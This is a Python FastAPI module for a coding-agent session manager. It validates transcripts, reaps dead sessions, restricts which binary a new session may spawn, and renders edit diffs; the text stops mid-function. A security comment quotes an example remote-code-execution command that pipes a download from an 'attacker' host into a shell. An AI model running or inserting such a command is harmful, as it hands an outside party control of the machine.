"""REST + WebSocket endpoints for Session Manager."""
from __future__ import annotations

import asyncio
import json
import logging
import os
import time
from collections import OrderedDict
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from functools import lru_cache
from pathlib import Path
from typing import Any

from fastapi import (
    APIRouter,
    HTTPException,
    Request,
    Response,
    WebSocket,
    WebSocketDisconnect,
)
from pydantic import BaseModel, Field

from csm.api._assets import asset, script_tag
from csm.api._deps import _require_access_ws
from csm.api._serialize import iso_utc
from csm.backends.base import Capability
from csm.config import settings
from csm.models import Session as SessionModel
from csm.models.session import SessionStatus, SessionType
from csm.modules.agent.jsonl_fast_tail import (
    JsonlFastTail,
    conversation_jsonl_path,
    get_history,
)
from csm.modules.agent.subagent_progress import (
    SubagentProgressPoller,
    subagent_transcript,
    subagents_dir,
)
from csm.modules.session_manager.launcher import LauncherError
from csm.modules.session_manager.manager import ClaudeSessionIdConflict, SessionManager
from csm.runtime.acp_client import AcpProcessExited, AcpProtocolError, AcpRemoteError
from csm.runtime.contracts import ControlKind, SessionFeature
from csm.runtime.store import IdempotencyConflict, RuntimeIdentityError, StaleInteraction

log = logging.getLogger(__name__)

# JSONL "meta" line types: emitted by claude before / around real
# conversation content but by themselves don't represent anything
# `--resume` can restore. A JSONL containing ONLY these lines is what
# claude writes when it starts up and dies within a few hundred ms
# (openpi incident: a 115-byte transcript that broke Resume 6× in a row
# because `jsonl_present=true` said "go ahead"). Message types that DO
# count as resumable content: "user", "assistant", "tool_use",
# "tool_result", "system" (transcript prompts).
_JSONL_META_TYPES = frozenset({
    "permission-mode",
    "file-history-snapshot",
    "summary",
})


@lru_cache(maxsize=2048)
def _jsonl_has_history_cached(path: str, mtime_ns: int, size: int) -> bool:
    """Scan one immutable `(path, mtime, size)` transcript snapshot.

    The cache key changes whenever Claude appends to or replaces a transcript,
    so repeated Session-list refreshes avoid rereading the same files while a
    newly-created first message still invalidates a previously empty result.
    ``mtime_ns`` and ``size`` are intentionally unused in the body: they are
    version components of the cache key.
    """
    del mtime_ns, size
    try:
        # Cap the scan to protect against pathological giant files —
        # 512KB is plenty to prove *some* real message exists at the
        # head of any transcript claude has written more than a few
        # exchanges to. This also caps a directory-listing hot path
        # cost at ~200 * 512KB = 100MB read per full serialize.
        with Path(path).open("r", encoding="utf-8", errors="replace") as f:
            scanned = 0
            for line in f:
                scanned += len(line)
                line = line.strip()
                if not line:
                    continue
                try:
                    obj = json.loads(line)
                except (json.JSONDecodeError, ValueError):
                    continue
                if not isinstance(obj, dict):
                    continue
                t = obj.get("type")
                if isinstance(t, str) and t not in _JSONL_META_TYPES:
                    return True
                if scanned >= 512 * 1024:
                    break
        return False
    except OSError:
        return False


def _jsonl_has_history(p: Path) -> bool:
    """True iff the JSONL contains at least one non-meta message line."""
    try:
        stat = p.stat()
    except OSError:
        return False
    return _jsonl_has_history_cached(str(p), stat.st_mtime_ns, stat.st_size)


def _jsonl_present(cwd: str, claude_sid: str | None) -> bool:
    """True iff the transcript file claude would `--resume` against exists
    AND contains at least one real message line.

    The "has content" half of this check is the fix for the openpi
    incident: claude sometimes crashes within ~500ms of spawn, leaving
    a JSONL that contains only meta lines (permission-mode,
    file-history-snapshot). The file exists on disk but `--resume`
    against it produces another crashing subprocess — every Resume
    click compounds the mess. Requiring real content here means
    `canResume` (frontend) and the /resume preflight (backend) both
    refuse the doomed spawn instead of retrying it.
    """
    if not claude_sid or not cwd:
        return False
    try:
        p = conversation_jsonl_path(settings.claude_projects_dir, cwd, claude_sid)
    except Exception:
        return False
    try:
        if not p.is_file():
            return False
    except OSError:
        return False
    return _jsonl_has_history(p)


# Result-cache for the session-LIST hot path only. `_jsonl_present` does two
# stat() syscalls per row (is_file + the stat that keys the read-cache); the
# list endpoint is polled every few seconds and serializes up to 500 rows, so
# on NFS / under high I/O-wait those ~1000 stats stall a single to_thread past
# axios's 30s timeout ("Could not sync sessions: timeout"). A transcript's
# present/has-history status is effectively stable (it doesn't revert), so a
# short TTL collapses repeated polls — and concurrent clients — to one FS pass.
# NOT used by the /resume preflight (line ~245), which must stay authoritative.
_JSONL_PRESENT_TTL_SEC = 20.0
_jsonl_present_cache: dict[tuple[str, str], tuple[bool, float]] = {}


def _jsonl_present_cached(cwd: str, claude_sid: str | None) -> bool:
    if not claude_sid or not cwd:
        return False
    key = (cwd, claude_sid)
    now = time.monotonic()
    hit = _jsonl_present_cache.get(key)
    if hit is not None and now - hit[1] < _JSONL_PRESENT_TTL_SEC:
        return hit[0]
    val = _jsonl_present(cwd, claude_sid)
    # Bound growth over long uptime (sessions come and go); simple clear on
    # overflow is fine — the cache repopulates lazily on the next serialize.
    if len(_jsonl_present_cache) > 4096:
        _jsonl_present_cache.clear()
    _jsonl_present_cache[key] = (val, now)
    return val


def _pid_is_alive(pid: int) -> bool:
    """Process existence probe that does not mistake Linux zombies for live."""
    try:
        stat = Path(f"/proc/{pid}/stat").read_text(encoding="utf-8")
        close_paren = stat.rfind(")")
        if close_paren >= 0 and stat[close_paren + 2 : close_paren + 3] in {"Z", "X"}:
            return False
    except FileNotFoundError:
        return False
    except (OSError, UnicodeError):
        pass
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    except OSError:
        return False
    return True

router = APIRouter(prefix="/api/sessions", tags=["sessions"])


def _mgr(request: Request) -> SessionManager:
    mgr = getattr(request.app.state, "session_manager", None)
    if mgr is None:
        raise HTTPException(status_code=503, detail="session manager not initialized")
    return mgr


# Fallback capability holders for apps built WITHOUT an AdapterRegistry —
# most unit tests construct a bare app. Both real adapters declare TRANSCRIPT
# and RESUME_SESSION, so answering "yes" for exactly these two reproduces the
# pre-capability behaviour instead of failing closed and breaking those tests.
_BUILTIN_AGENTS = frozenset({"claude", "codex"})


def _agent_supports(app: Any, agent: str, cap: Any) -> bool:
    """Does `agent`'s adapter declare `cap`?

    Replaces the `agent in ("claude", "codex")` tests that used to be spelled
    out across this module. Those were never really about identity — they
    asked "does this have a transcript I can read" and "can this be resumed"
    — and they answer wrongly for any adapter added later. A registry entry
    with an empty capability set (a CLI we can only give a PTY to) must fall
    out of chat, resume and transcript lookup on its own, without a fourth
    name being threaded through every call site.
    """
    reg = getattr(getattr(app, "state", None), "adapter_registry", None)
    if reg is None:
        return agent in _BUILTIN_AGENTS
    try:
        adapter = reg.get(agent)
    except Exception:
        # Unregistered agent — nothing can be claimed about it.
        return False
    return cap in adapter.capabilities


def _expected_argv0(app: Any, agent: str) -> str:
    """The one binary `POST /api/sessions` will accept as argv[0] for `agent`.

    Read off the adapter's own `default_argv()` instead of a hardcoded
    {claude: claude, codex: codex} map: a newly registered adapter becomes
    spawnable the moment it declares its command, with no second place to
    remember. Also handles the case the old map could not — an adapter whose
    id differs from its binary (`cursor-agent`, `deepcode`).
    """
    reg = getattr(getattr(app, "state", None), "adapter_registry", None)
    if reg is not None:
        try:
            default = reg.get(agent).default_argv()
        except Exception:
            default = ""
        if default and default.split():
            return default.split()[0]
    # No registry (bare-app unit tests) — same answer the old map's `.get()`
    # default gave.
    return agent


async def _resolve_effective_agent(
    request: Request, requested: str | None,
) -> str:
    """Multi-agent v2 resolution chain for POST /api/sessions.

    Precedence: explicit request field > UserPreference.default_agent >
    hardcoded 'claude' fallback. Raises HTTPException(400) on unknown
    explicit agent (via `resolve_agent` -> UnknownAgentError).

    Registry / preference are optional (tests may skip them) — those
    tests use the hardcoded 'claude' fallback.
    """
    from csm.backends.errors import UnknownAgentError
    reg = getattr(request.app.state, "adapter_registry", None)
    sm = getattr(request.app.state, "sessionmaker", None)
    user_default = "claude"
    if sm is not None:
        from csm.models import UserPreference
        try:
            async with sm() as db:
                pref = await db.get(UserPreference, 1)
                if pref is not None:
                    user_default = pref.default_agent
        except Exception:
            # DB unavailable — fall back to hardcoded default rather than
            # 500-ing the session-create request. Prefer to spawn than
            # to block.
            pass
    if reg is not None:
        from csm.backends.resolver import resolve_agent
        try:
            return resolve_agent(
                explicit=requested,
                context_default=None,
                user_default=user_default,
                registry=reg,
            )
        except UnknownAgentError as e:
            raise HTTPException(status_code=400, detail=str(e))
    return requested or user_default


class CreateSessionBody(BaseModel):
    cwd: str
    type: SessionType = SessionType.INTERACTIVE
    title: str | None = None
    initial_prompt: str | None = None
    run_id: str | None = None
    argv: list[str] | None = None
    session_project_id: str | None = None
    # Which CLI-adapter to use. Free-form string — must match a name in
    # the AdapterRegistry. Defaults to the user's default (resolved by
    # the API handler; the field itself is optional so the client can omit).
    # `backend` is accepted as a deprecated alias for one release.
    agent: str | None = None
    backend: str | None = None  # deprecated alias for `agent`
    profile_id: str | None = None
    # Return the durable STARTING row before ACP session/new finishes so the
    # client can answer a permission request raised during bootstrap.
    start_async: bool = False
    # Catalogue launcher id (e.g. "stepcode") that wraps the agent's own
    # command. Orthogonal to `agent`: the wrapped agent keeps every
    # capability, so the row stays fully chattable / resumable.
    launcher: str | None = None
    # Opt-in to Claude Code's background mode (`/background`, Ctrl+B). Off by
    # default — see Session.allow_background for why.
    allow_background: bool = False


def _resumable(
    row: Any,
    agent: str,
    runtime: dict[str, Any] | None,
    *,
    jsonl_present: bool,
    rollout_path: str | None,
) -> bool:
    """Can `POST /api/sessions/{sid}/resume` actually restore this row?

    This is a PREDICTION, not the check — the endpoint below still decides and
    can still refuse (a missing cwd, a superseded chain). Its job is to stop
    the UI offering a button that is guaranteed to 422, and it must stay in
    step with the endpoint's rules. Kept next to `_serialize` rather than in a
    client so the two cannot drift.

    Adapter-agnostic on purpose: `RESUME_SESSION` is a declared capability, and
    a name list here is the same bug the capability set was introduced to kill.
    """
    if getattr(row, "superseded_by", None):
        # Resuming this row would fork the chain twice; the endpoint answers
        # 409 and points at the live tail instead.
        return False
    if runtime is not None and runtime.get("control") == ControlKind.ACP.value:
        # An ACP row resumes by reopening its conversation, which requires the
        # profile to have kept the `resume` feature after the handshake.
        return bool(row.external_session_id) and "resume" in (runtime.get("features") or [])
    if agent == "claude":
        return bool(row.external_session_id) and jsonl_present
    if agent == "codex":
        return bool(row.external_session_id or rollout_path)
    # Every other catalogued CLI restores its own session by native id.
    try:
        from csm.backends.catalogue import load_catalogue

        spec = next((s for s in load_catalogue() if s.id == agent), None)
    except Exception:
        spec = None
    if spec is None:
        return False
    return any(
        SessionFeature.RESUME.value in {f.value for f in profile.features}
        for profile in spec.profiles
    ) and bool(row.external_session_id)


def _serialize(row, *, check_jsonl: bool = True) -> dict[str, Any]:
    # `agent` is the canonical field name from v2. `backend` and
    # `codex_rollout_path` are echoed as aliases for one release so
    # existing clients don't break; new code should read `agent` /
    # `rollout_path`.
    agent = row.agent if hasattr(row, "agent") else "claude"
    rollout_path = row.rollout_path if hasattr(row, "rollout_path") else None
    binding = getattr(row, "runtime_binding", None)
    runtime = None
    if binding is not None:
        runtime = {
            "binding_id": binding.id,
            "conversation_id": binding.conversation_id,
            "runtime_epoch": binding.runtime_epoch,
            "profile_id": binding.profile_id,
            "profile_schema_version": binding.profile_schema_version,
            "control": binding.control_kind,
            "events": binding.event_kind,
            "protocol_version": binding.protocol_version,
            "features": list(binding.feature_snapshot or []),
        }
    jsonl_present = (
        _jsonl_present(row.cwd, row.external_session_id)
        if agent == "claude" and check_jsonl
        else False
    )
    return {
        "id": row.id,
        "title": row.title,
        "title_manual": bool(getattr(row, "title_manual", False)),
        "type": row.type.value if hasattr(row.type, "value") else row.type,
        "cwd": row.cwd,
        "status": row.status.value if hasattr(row.status, "value") else row.status,
        "pid": row.pid,
        "started_at": iso_utc(row.started_at),
        "ended_at": iso_utc(row.ended_at),
        "exit_code": row.exit_code,
        "external_session_id": row.external_session_id,
        "agent": agent,
        # History viewing is independent of the immutable PTY/ACP profile.
        "native_history": (agent == "opencode" and bool(row.external_session_id)
                           and (binding is None or binding.control_kind == "pty")),
        "launcher": getattr(row, "launcher", None),
        "allow_background": bool(getattr(row, "allow_background", False)),
        "rollout_path": rollout_path,
        # Deprecated aliases (one-release compat window). New consumers should
        # use `external_session_id` (adapter-neutral) and `agent` / `rollout_path`.
        "claude_session_id": row.external_session_id,
        "backend": agent,
        "codex_rollout_path": rollout_path,
        "superseded_by": row.superseded_by,
        # List endpoints fill this asynchronously in `_serialize_list_rows`;
        # single-row mutation/detail responses keep the direct disk-truth
        # check so Resume availability is immediately accurate.
        # Deliberately still a name test, not a capability one: the field
        # name is the contract — it means "claude's JSONL convention", not
        # "has a transcript". Codex bears a transcript and is False here too.
        # Any other agent is False, which is already the right answer.
        "jsonl_present": jsonl_present,
        # Whether Resume is offered for this row, decided HERE so the two
        # clients never maintain their own agent allow-list. Both used to:
        # a hardcoded ["opencode","cursor-agent","pi"] in Sessions.vue,
        # SessionTreeNode.vue and the resume endpoint, which is why a new
        # adapter needed three edits before its Resume button worked.
        # Keyed on the adapter's declared capability, not its name.
        "resumable": _resumable(row, agent, runtime, jsonl_present=jsonl_present,
                                rollout_path=rollout_path),
        "associated_run_id": row.associated_run_id,
        "tags": row.tags or [],
        "last_activity_ts": iso_utc(row.last_activity_ts),
        "current_tool": row.current_tool,
        "last_assistant_msg": row.last_assistant_msg,
        "unread_count": row.unread_count,
        "session_project_id": row.session_project_id,
        "pinned": bool(row.pinned),
        "manual_unread": bool(row.manual_unread),
        "highlighted": bool(getattr(row, "highlighted", False)),
        "archived_at": iso_utc(getattr(row, "archived_at", None)),
        # Additive vNext contract. Legacy rows/mocks without a binding return
        # null and retain every pre-existing top-level field unchanged.
        "runtime": runtime,
    }


async def _serialize_list_rows(rows: list[Any]) -> list[dict[str, Any]]:
    """Serialize a list without blocking the asyncio request loop on disk I/O.

    Session rows themselves are copied synchronously while their SQLAlchemy
    attributes are available in the request task. Only the filesystem-bound
    Claude transcript checks run in a worker thread. Cached transcripts turn
    the common SSE reconciliation path into cheap stat calls.
    """
    items = [_serialize(row, check_jsonl=False) for row in rows]
    checks = [
        (index, row.cwd, row.external_session_id)
        for index, row in enumerate(rows)
        if items[index]["agent"] == "claude"
    ]
    if checks:
        present = await asyncio.to_thread(
            lambda: [
                (index, _jsonl_present_cached(cwd, external_id))
                for index, cwd, external_id in checks
            ]
        )
        for index, value in present:
            items[index]["jsonl_present"] = value
    return items


@router.post("")
async def create_session(body: CreateSessionBody, request: Request, response: Response):
    # C2 (slot 2): argv[0] LAN-RCE guard. POST /api/sessions accepts an
    # `argv` list that is handed straight to PtyProcess.spawn — combined
    # with an explicitly configured 0.0.0.0 bind, any LAN peer could otherwise spawn
    # `["/bin/sh", "-c", "curl attacker|sh"]` as the CSM user. Restrict
    # argv[0] to "claude" (the only real workload); set
    # CSM_ALLOW_ARBITRARY_ARGV=1 to bypass for dev / test.
    # Multi-agent v2: `agent` is the canonical field; `backend` still
    # accepted as deprecated alias for one release. Resolve via the
    # standard chain: explicit > (context_default N/A for sessions) >
    # user_default.
    requested_agent = body.agent or body.backend  # accept legacy field
    effective_agent = await _resolve_effective_agent(request, requested_agent)
    # Ask the registry rather than re-reading the flag here. One reader means
    # spawn and event-ingestion can't disagree about whether an adapter is on
    # (they did: this used `settings`, which loads `.env`, while the registry
    # read os.environ alone). It also generalises — a future adapter gets the
    # same gate for free instead of another hardcoded branch.
    from csm.backends.registry import is_agent_enabled

    if not is_agent_enabled(effective_agent):
        flag = f"CSM_ENABLE_{effective_agent.upper()}"
        raise HTTPException(
            status_code=400,
            detail=(
                f"agent={effective_agent!r} is disabled by {flag}=0. "
                f"Remove the override or set {flag}=1."
            ),
        )
    runtime_profile = None
    from csm.backends.catalogue import build_spawn_argv, load_catalogue, resolve_binary
    spawn_argv = body.argv
    spec = next((entry for entry in load_catalogue()
                 if entry.id == effective_agent and entry.kind == "external"), None)
    if spec is not None:
        if body.profile_id:
            selected = next((profile for profile in spec.profiles
                             if profile.id == body.profile_id), None)
        else:
            selected = next((profile for profile in spec.profiles
                             if profile.recommended), None)
        if body.profile_id and selected is None:
            raise HTTPException(status_code=400, detail="unknown runtime profile")
        if selected is not None:
            binary = resolve_binary(spec)
            if binary is None:
                raise HTTPException(status_code=410, detail=f"{effective_agent} CLI is not installed")
            runtime_profile = replace(
                selected, command=tuple(part.replace("{bin}", binary)
                                        for part in selected.command)
            )
            if runtime_profile.control is ControlKind.ACP:
                legacy_default_argv = build_spawn_argv(spec, binary)
                if (body.argv and body.argv != legacy_default_argv) or body.launcher or body.allow_background:
                    raise HTTPException(
                        status_code=400,
                        detail="ACP profile accepts only the catalogue default argv, without launcher or background mode",
                    )
                # Older desktop clients always echo the selected adapter's
                # default PTY argv. It is metadata, not a request to bypass
                # the recommended structured profile.
                spawn_argv = None
            else:
                spawn_argv = body.argv or list(runtime_profile.command)
    elif body.profile_id:
        raise HTTPException(status_code=400, detail="agent has no runtime profiles")
    if body.argv is not None and len(body.argv) > 0 and spawn_argv is not None:
        # argv[0] allowlist depends on adapter so codex sessions aren't
        # rejected as "not claude".
        expected = _expected_argv0(request.app, effective_agent)
        if body.argv[0] != expected:
            if os.getenv("CSM_ALLOW_ARBITRARY_ARGV") != "1":
                raise HTTPException(
                    status_code=400,
                    detail=(
                        f"argv[0] must be {expected!r} for agent={effective_agent!r}; "
                        f"got {body.argv[0]!r}. "
                        "Set CSM_ALLOW_ARBITRARY_ARGV=1 to override (dev only)."
                    ),
                )
    if not Path(body.cwd).is_dir():
        raise HTTPException(
            status_code=400,
            detail="cwd does not exist or is not a directory",
        )
    if body.start_async and (
        runtime_profile is None or runtime_profile.control is not ControlKind.ACP
    ):
        raise HTTPException(status_code=422, detail="start_async requires an ACP profile")
    mgr = _mgr(request)
    try:
        create_args = dict(
            cwd=body.cwd,
            type=body.type,
            title=body.title,
            initial_prompt=body.initial_prompt,
            run_id=body.run_id,
            argv=spawn_argv,
            agent=effective_agent,
            launcher=body.launcher,
            allow_background=body.allow_background,
            runtime_profile=runtime_profile,
        )
        if body.start_async:
            ready: asyncio.Future[str] = asyncio.get_running_loop().create_future()

            def announce_placeholder(sid: str) -> None:
                if not ready.done():
                    ready.set_result(sid)

            task = asyncio.create_task(mgr.create_session(
                **create_args, on_acp_placeholder=announce_placeholder,
            ))
            done, _ = await asyncio.wait({ready, task}, return_when=asyncio.FIRST_COMPLETED)
            if task in done:
                row = task.result()
            else:
                sid = ready.result()
                row = await mgr.get_session(sid)
                assert row is not None

                def observe_startup(finished: asyncio.Task) -> None:
                    try:
                        finished.result()
                    except asyncio.CancelledError:
                        pass
                    except Exception:
                        log.exception("asynchronous ACP startup failed sid=%s", sid)

                task.add_done_callback(observe_startup)
                response.status_code = 202
        else:
            row = await mgr.create_session(**create_args)
    except LauncherError as e:
        # Unknown / uninstalled / wrong-agent launcher. 400 rather than a
        # silent unwrapped spawn: the whole point of choosing one is which
        # account and model the session runs on.
        raise HTTPException(status_code=400, detail=str(e))
    except ClaudeSessionIdConflict as e:
        raise HTTPException(
            status_code=409,
            detail=f"external_session_id {e.external_session_id} is already claimed by a live session",
        )
    except FileNotFoundError as e:
        raise HTTPException(status_code=410, detail=f"ACP command or cwd not found: {e}")
    except PermissionError as e:
        raise HTTPException(status_code=403, detail=f"permission denied: {e}")
    except (ValueError, RuntimeIdentityError) as e:
        raise HTTPException(status_code=409, detail=str(e))
    except AcpRemoteError as e:
        raise HTTPException(status_code=422, detail=str(e)) from e
    except (AcpProtocolError, AcpProcessExited) as e:
        raise HTTPException(status_code=502, detail=str(e)) from e
    except TimeoutError as e:
        raise HTTPException(status_code=504, detail="ACP startup timed out") from e
    # Apply session_project_id if the client provided one. Done as a
    # post-create UPDATE so create_session's signature stays stable across
    # every caller (AutomationRunner, WorkflowOrchestrator etc. don't care
    # about this field).
    if body.session_project_id:
        from csm.models.session import Session as _Session
        sm = request.app.state.sessionmaker
        async with sm() as db:
            sess = await db.get(_Session, row.id)
            if sess is not None:
                sess.session_project_id = body.session_project_id
                await db.commit()
                await db.refresh(sess)
                row = sess
    return _serialize(row)


@router.get("")
async def list_sessions(
    request: Request,
    status: str | None = None,
    type: str | None = None,
    limit: int = 200,
    offset: int = 0,
    include_agents: bool = False,
    order: str = "started_at",
):
    """List sessions. By default agent-typed rows (chat_agent) are hidden —
    they're private state owned by the agent subsystem and should not pollute
    the user-facing Sessions view. Pass `include_agents=true` to include them,
    or pass `type=chat_agent,...` explicitly (an explicit type filter wins
    over the default exclusion)."""
    mgr = _mgr(request)
    status_in = [SessionStatus(s) for s in status.split(",")] if status else None
    if type:
        type_in: list[SessionType] | None = [SessionType(t) for t in type.split(",")]
    elif include_agents:
        type_in = None
    else:
        type_in = [SessionType.INTERACTIVE, SessionType.AUTO]
    limit = min(max(1, limit), 500)
    offset = max(0, offset)
    rows, total = await asyncio.gather(
        mgr.list_sessions(
            status_in=status_in,
            type_in=type_in,
            limit=limit,
            offset=offset,
            # Whitelisted rather than passed through: this reaches an ORDER BY,
            # and "the caller only ever sends one of two values" is not a
            # property this endpoint can check for its callers.
            order="ended_at" if order == "ended_at" else "started_at",
        ),
        mgr.count_sessions(status_in=status_in, type_in=type_in),
    )
    # Do not infer dangling ``superseded_by`` pointers from this page alone.
    # With pagination the successor may simply live on another page. Purge
    # already clears predecessor pointers transactionally.
    # Zombie-row self-heal: for any row still shown as running-ish whose
    # recorded PID is dead, transition to CRASHED. Covers the case where
    # a resumed claude subprocess died so fast that its SessionEnd hook
    # raced create_session's commit and got dropped — without this the
    # UI keeps showing a dead session in Active and blocks the user's
    # next Resume attempt on the predecessor.
    live_states = {
        SessionStatus.RUNNING, SessionStatus.STARTING,
        SessionStatus.IDLE, SessionStatus.WAITING_INPUT,
        SessionStatus.WAITING_AUTH,
    }
    to_reap: list[SessionModel] = []
    for r in rows:
        if r.status not in live_states or not r.pid:
            continue
        if not _pid_is_alive(r.pid):
            to_reap.append(r)
    if to_reap:
        from csm.utils.time import now_utc_naive
        sm_ = request.app.state.sessionmaker
        async with sm_() as db:
            now = now_utc_naive()
            for stale in to_reap:
                fresh = await db.get(SessionModel, stale.id)
                if fresh is None or fresh.status not in live_states or not fresh.pid:
                    continue
                # Recheck under the write session to avoid a TOCTOU with
                # a concurrent /resume that just promoted the row.
                if _pid_is_alive(fresh.pid):
                    continue  # became alive between reads — leave alone
                fresh.status = SessionStatus.CRASHED
                fresh.ended_at = fresh.ended_at or now
                # Reflect back onto the in-memory row so the response
                # already shows the transition (users don't have to
                # refresh a second time to see it).
                stale.status = SessionStatus.CRASHED
                stale.ended_at = fresh.ended_at
            await db.commit()
    serialized_rows = await _serialize_list_rows(rows)
    return {
        "count": total,
        "page_count": len(rows),
        "offset": offset,
        "has_more": offset + len(rows) < total,
        "items": serialized_rows,
    }


@router.post("/reap-stale")
async def reap_stale_sessions(request: Request) -> dict[str, Any]:
    """Sweep Session rows stuck at `running` whose PID no longer exists.

    Root incident: when a resumed claude subprocess dies immediately (bad
    --resume sid → JSONL missing → subprocess exit within ~200ms), CSM's
    SessionEnd hook can race the create_session commit and get dropped
    as "unknown session". Meanwhile the PTY reader task should notice
    EOF and mark CRASHED, but empirically that path also drops the
    signal in edge cases. Result: zombie `running` rows with dead PIDs
    that block re-Resume from the predecessor.

    This endpoint is a manual + startup safety net. Idempotent; returns
    the list of ids we transitioned to CRASHED.
    """
    from sqlalchemy import select as _select

    reaped: list[dict[str, Any]] = []
    sm_ = request.app.state.sessionmaker
    async with sm_() as db:
        stmt = _select(SessionModel).where(
            SessionModel.status.in_((
                SessionStatus.RUNNING,
                SessionStatus.STARTING,
                SessionStatus.WAITING_AUTH,
                SessionStatus.WAITING_INPUT,
                SessionStatus.IDLE,
            ))
        )
        candidates = (await db.execute(stmt)).scalars().all()
        from csm.utils.time import now_utc_naive
        now = now_utc_naive()
        for r in candidates:
            if not r.pid:
                # No PID recorded — can't verify liveness. Skip.
                continue
            alive = _pid_is_alive(r.pid)
            if alive:
                continue
            # PID dead → row is a zombie. Transition to CRASHED and record.
            r.status = SessionStatus.CRASHED
            r.ended_at = r.ended_at or now
            reaped.append({
                "id": r.id,
                "title": r.title,
                "pid": r.pid,
                "prior_status": "running",
            })
        if reaped:
            await db.commit()
    return {"reaped": len(reaped), "items": reaped}


@router.get("/{sid}")
async def get_session(sid: str, request: Request):
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    return _serialize(row)


@router.post("/archive-ended")
async def archive_ended_sessions(request: Request):
    """Soft-archive every unarchived ended interactive session atomically."""
    from sqlalchemy import update

    from csm.utils.time import now_utc_naive

    sm = request.app.state.sessionmaker
    async with sm() as db:
        result = await db.execute(
            update(SessionModel)
            .where(
                SessionModel.type == SessionType.INTERACTIVE,
                SessionModel.status.in_((SessionStatus.EXITED, SessionStatus.CRASHED)),
                SessionModel.archived_at.is_(None),
            )
            .values(archived_at=now_utc_naive())
        )
        await db.commit()
    return {"archived": int(result.rowcount or 0)}


# --- Session Changes panel: per-session file edit history from JSONL ---
#
# Data source is the agent transcript (Claude project JSONL or Codex rollout),
# NOT the current filesystem or git. That means:
#   - a file that was edited then reverted still shows the edit here
#   - manual user edits between agent turns are invisible (the transcript
#     only records tool-mediated changes)
#   - if the agent has pruned the JSONL, we return an empty list, not 404
#     (the row still exists in CSM's DB — just no editing history to show)
async def _load_edits_for_session(
    request: Request, sid: str,
):
    """Common preamble for the two changes endpoints: resolve row → JSONL path
    → parse. Returns (row, edits). Raises HTTPException for the row-level 404."""
    from csm.modules.session_manager.changes import (
        find_codex_rollout,
        parse_codex_edits_from_rollout,
        parse_edits_from_jsonl,
    )

    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    if not row.cwd:
        return row, []

    agent = getattr(row, "agent", "claude") or "claude"
    if not _agent_supports(request.app, agent, Capability.TRANSCRIPT):
        # PTY-only adapter: there is no transcript to diff. Empty list rather
        # than falling through to the claude branch below, which would build a
        # JSONL path that cannot exist and report "no edits" for the wrong
        # reason.
        return row, []
    # Reached only by transcript-bearing adapters. The claude/codex split is
    # over file-layout convention, not capability; a third such adapter should
    # move this onto the adapter (a `transcript_path()` method) rather than
    # adding a third branch.
    if agent == "codex":
        rollout: Path | None = None
        if row.rollout_path:
            candidate = Path(row.rollout_path)
            try:
                if candidate.is_file():
                    rollout = candidate
            except OSError:
                pass
        if rollout is None:
            rollout = await asyncio.to_thread(
                find_codex_rollout,
                settings.codex_sessions_dir,
                external_session_id=row.external_session_id,
                cwd=row.cwd,
                started_at=row.started_at,
            )
        if rollout is None:
            return row, []
        edits = await asyncio.to_thread(
            parse_codex_edits_from_rollout,
            rollout,
            cwd=row.cwd,
        )
        return row, _edits_in_session_window(row, edits)

    if not row.external_session_id:
        return row, []
    try:
        jp = conversation_jsonl_path(
            settings.claude_projects_dir, row.cwd, row.external_session_id,
        )
    except Exception:
        return row, []
    return row, _edits_in_session_window(row, parse_edits_from_jsonl(jp))


def _edits_in_session_window(row, edits: list) -> list:
    """Keep transcript edits attributable to this CSM row.

    Claude resume chains and Codex continued rollouts reuse one artifact,
    otherwise every row in the chain misleadingly reports the full
    conversation history as "this session". Timestamp-less legacy records
    are retained because there is no safer attribution signal.
    """
    start = row.started_at
    if start is None:
        return edits
    if start.tzinfo is None:
        start = start.replace(tzinfo=UTC)
    else:
        start = start.astimezone(UTC)
    start -= timedelta(seconds=10)
    end = row.ended_at
    if end is not None:
        if end.tzinfo is None:
            end = end.replace(tzinfo=UTC)
        else:
            end = end.astimezone(UTC)
        end += timedelta(seconds=10)

    out = []
    for edit in edits:
        raw = getattr(edit, "ts", "")
        if not raw:
            out.append(edit)
            continue
        try:
            stamp = datetime.fromisoformat(raw.replace("Z", "+00:00"))
            if stamp.tzinfo is None:
                stamp = stamp.replace(tzinfo=UTC)
            else:
                stamp = stamp.astimezone(UTC)
        except (TypeError, ValueError):
            out.append(edit)
            continue
        if stamp < start or (end is not None and stamp > end):
            continue
        out.append(edit)
    return out


_HUNK_HEADER_RE = _re_compile_hunk_header = None  # populated lazily below


def _reverse_apply_edits(disk_content: str | None, edits: list) -> str | None:
    """Reconstruct the pre-session file content by reverse-applying edits.

    We walk `edits` in **reverse** chronological order and replace each
    `new_string` with the corresponding `old_string`. This gives us the
    state of the file at session start, which we can then diff against
    the current disk content for a "one cumulative view" render.

    Returns `None` (caller falls back to per-edit view) if:
      - disk_content is None (file gone / unreadable)
      - any edit lacks a baseline (a Claude Write or Codex move/delete
        metadata record)
      - a MultiEdit-sub or Edit's `new_string` can't be found in the
        current-state buffer (later edit rewrote the region, or the
        user manually reverted)

    Best-effort by design — a returned `None` isn't an error, just a
    signal that the fallback per-edit view is safer than a partially-
    reconstructed misleading diff.
    """
    if disk_content is None:
        return None
    state = disk_content
    for edit in reversed(edits):
        if edit.tool == "Write" or edit.old is None:
            return None
        # `find` (not `rfind`): first occurrence is the safe pick — the
        # region claude edited was written most recently, so it should
        # appear before any residual earlier copies.
        idx = state.find(edit.new)
        if idx < 0:
            return None
        state = state[:idx] + edit.old + state[idx + len(edit.new):]
    return state


def _render_diff_table(diff_text: str, code_lexer) -> str:
    """Render unified diff as a 3-column table: old-ln / new-ln / code.

    Each code line gets per-language syntax highlighting via the provided
    pygments lexer (or plain HTML-escaped text if no lexer is available).
    Rows get `.diff-add`, `.diff-del`, `.diff-ctx`, `.diff-hunk` classes
    for row-level background tinting (VS Code / GitHub inline-diff style).
    Line numbers are computed from the `@@ -a,b +c,d @@` hunk headers.

    Returns a `<table class="diff-table">` string ready to be embedded
    in a diff-card body.
    """
    import re

    from pygments import highlight
    from pygments.formatters import HtmlFormatter

    from csm.api.files import _html_escape

    global _HUNK_HEADER_RE
    if _HUNK_HEADER_RE is None:
        _HUNK_HEADER_RE = re.compile(r"^@@ -(\d+)(?:,\d+)? \+(\d+)(?:,\d+)? @@")

    code_formatter = (
